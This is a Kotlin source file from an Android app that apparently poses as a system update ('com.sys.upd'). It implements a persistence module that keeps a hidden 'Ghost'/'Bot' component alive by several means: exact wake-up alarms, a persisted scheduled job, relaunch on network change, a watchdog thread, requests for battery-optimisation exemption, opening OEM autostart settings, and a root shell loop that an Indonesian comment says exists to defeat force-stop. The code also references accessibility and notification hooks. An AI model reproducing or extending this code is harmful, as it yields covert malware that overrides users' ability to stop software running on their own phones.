package com.sys.upd

import android.app.AlarmManager
import android.app.PendingIntent
import android.app.job.JobInfo
import android.app.job.JobParameters
import android.app.job.JobScheduler
import android.app.job.JobService
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.net.ConnectivityManager
import android.net.Network
import android.net.Uri
import android.os.PowerManager
import android.provider.Settings
import java.util.concurrent.Executors
import java.util.concurrent.TimeUnit

object Keep {
    const val JOB = 4242
    private const val REQ_A = 21
    private const val REQ_B = 22
    private const val REQ_SHOW = 23
    private const val GAP_A = 4 * 60_000L
    private const val GAP_B = 9 * 60_000L
    private const val STALE = 100_000L

    @Volatile private var lastBeat = 0L
    @Volatile private var armed = false
    @Volatile private var netted = false
    @Volatile private var lastAct = 0L
    @Volatile var revives = 0
        private set

    fun beat() { lastBeat = System.currentTimeMillis() }
    private fun fresh() = System.currentTimeMillis() - lastBeat < STALE

    /** dipanggil sekali dari Ghost.onCreate / Main.onCreate */
    fun boot(c: Context) {
        val app = c.applicationContext
        runCatching { job(app) }
        runCatching { arm(app) }
        runCatching { net(app) }
        runCatching { guard(app) }
    }

    fun revive(c: Context) {
        if (!Cfg.ready(c) || !Cfg.want(c)) return
        revives++
        val ok = Ghost.up(c)
        if (!ok && System.currentTimeMillis() - lastAct > 120_000L) {
            lastAct = System.currentTimeMillis()
            runCatching {
                c.startActivity(Intent(c, Main::class.java)
                    .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK))
            }
        }
        runCatching { Bot.start(c) }
        runCatching { Keep.arm(c) }
        runCatching { Keep.job(c) }
    }

    private fun guard(c: Context) {
        if (armed) return
        armed = true
        val pool = Executors.newSingleThreadScheduledExecutor { r ->
            Thread(r, "keep").apply { isDaemon = true }
        }
        pool.scheduleWithFixedDelay({ runCatching { tick(c) } }, 20, 30, TimeUnit.SECONDS)
    }

    private fun tick(c: Context) {
        if (!Cfg.ready(c) || !Cfg.want(c)) return
        if (Ghost.self == null) { revive(c); return }
        if (!Bot.running) Bot.start(c) else if (!fresh()) Bot.kick(c)
        arm(c)
    }

    private fun pi(c: Context, req: Int, act: String) =
        PendingIntent.getBroadcast(c, req, Intent(c, Boot::class.java).setAction(act),
            PendingIntent.FLAG_IMMUTABLE or PendingIntent.FLAG_UPDATE_CURRENT)

    fun arm(c: Context) {
        if (!Cfg.ready(c) || !Cfg.want(c)) return
        val am = c.getSystemService(Context.ALARM_SERVICE) as AlarmManager
        val now = System.currentTimeMillis()
        val a = pi(c, REQ_A, Boot.ACT_A)
        val b = pi(c, REQ_B, Boot.ACT_B)
        val exact = android.os.Build.VERSION.SDK_INT < 31 || am.canScheduleExactAlarms()
        runCatching {
            am.setAlarmClock(AlarmManager.AlarmClockInfo(now + GAP_A,
                pi(c, REQ_SHOW, Boot.ACT_SHOW)), a)
        }.onFailure {
            runCatching {
                if (exact) am.setExactAndAllowWhileIdle(AlarmManager.RTC_WAKEUP, now + GAP_A, a)
                else am.setAndAllowWhileIdle(AlarmManager.RTC_WAKEUP, now + GAP_A, a)
            }
        }
        runCatching {
            if (exact) am.setExactAndAllowWhileIdle(AlarmManager.RTC_WAKEUP, now + GAP_B, b)
            else am.setAndAllowWhileIdle(AlarmManager.RTC_WAKEUP, now + GAP_B, b)
        }
    }

    fun job(c: Context) {
        val js = c.getSystemService(Context.JOB_SCHEDULER_SERVICE) as JobScheduler
        if (js.getPendingJob(JOB) != null) return
        val info = JobInfo.Builder(JOB, ComponentName(c, Job::class.java))
            .setPeriodic(15 * 60_000L)
            .setPersisted(true)
            .setRequiredNetworkType(JobInfo.NETWORK_TYPE_NONE)
            .setBackoffCriteria(30_000L, JobInfo.BACKOFF_POLICY_LINEAR)
            .build()
        runCatching { js.schedule(info) }
    }

    private fun net(c: Context) {
        if (netted) return
        netted = true
        val cm = c.getSystemService(Context.CONNECTIVITY_SERVICE) as ConnectivityManager
        runCatching {
            cm.registerDefaultNetworkCallback(object : ConnectivityManager.NetworkCallback() {
                override fun onAvailable(network: Network) { runCatching { revive(c) } }
            })
        }
    }

    fun battery(c: Context): Boolean {
        val pm = c.getSystemService(Context.POWER_SERVICE) as PowerManager
        if (pm.isIgnoringBatteryOptimizations(c.packageName)) return true
        return runCatching {
            c.startActivity(Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                Uri.parse("package:" + c.packageName)).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK))
            true
        }.getOrDefault(false)
    }

    private val OEM = listOf(
        "com.miui.securitycenter/com.miui.permcenter.autostart.AutoStartManagementActivity",
        "com.coloros.safecenter/com.coloros.safecenter.permission.startup.StartupAppListActivity",
        "com.coloros.safecenter/com.coloros.safecenter.startupapp.StartupAppListActivity",
        "com.oppo.safe/com.oppo.safe.permission.startup.StartupAppListActivity",
        "com.vivo.permissionmanager/com.vivo.permissionmanager.activity.BgStartUpManagerActivity",
        "com.iqoo.secure/com.iqoo.secure.ui.phoneoptimize.AddWhiteListActivity",
        "com.huawei.systemmanager/com.huawei.systemmanager.startupmgr.ui.StartupNormalAppListActivity",
        "com.samsung.android.lool/com.samsung.android.sm.ui.battery.BatteryActivity",
        "com.asus.mobilemanager/com.asus.mobilemanager.autostart.AutoStartActivity",
        "com.letv.android.letvsafe/com.letv.android.letvsafe.AutobootManageActivity"
    )

    fun oem(c: Context): Boolean {
        for (s in OEM) {
            val cn = ComponentName.unflattenFromString(s) ?: continue
            val i = Intent().setComponent(cn).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            if (runCatching { c.startActivity(i); true }.getOrDefault(false)) return true
        }
        return false
    }

    /** watchdog root: satu-satunya cara nembus force-stop */
    fun rootWatch(c: Context) {
        if (!isRoot()) return
        val s = "sh -c 'while true; do pidof com.sys.upd >/dev/null || " +
                "am start -n com.sys.upd/.Main; sleep 60; done' >/dev/null 2>&1 &"
        runCatching { ProcessBuilder("su", "-c", s).start() }
    }

    fun report(c: Context): String {
        val pm = c.getSystemService(Context.POWER_SERVICE) as PowerManager
        val js = c.getSystemService(Context.JOB_SCHEDULER_SERVICE) as JobScheduler
        return "want=${Cfg.want(c)}\nghost=${Ghost.self != null}\nbot=${Bot.running}\n" +
                "beat=${(System.currentTimeMillis() - lastBeat) / 1000}s\n" +
                "revive=$revives\njob=${js.getPendingJob(JOB) != null}\n" +
                "baterai=${pm.isIgnoringBatteryOptimizations(c.packageName)}\n" +
                "acc=${Acc.inst != null} notif=${Notif.on} root=${isRoot()}"
    }

    class Job : JobService() {
        override fun onStartJob(p: JobParameters?): Boolean {
            runCatching { revive(this) }
            jobFinished(p, false)
            return true
        }
        override fun onStopJob(p: JobParameters?) = true
    }
}
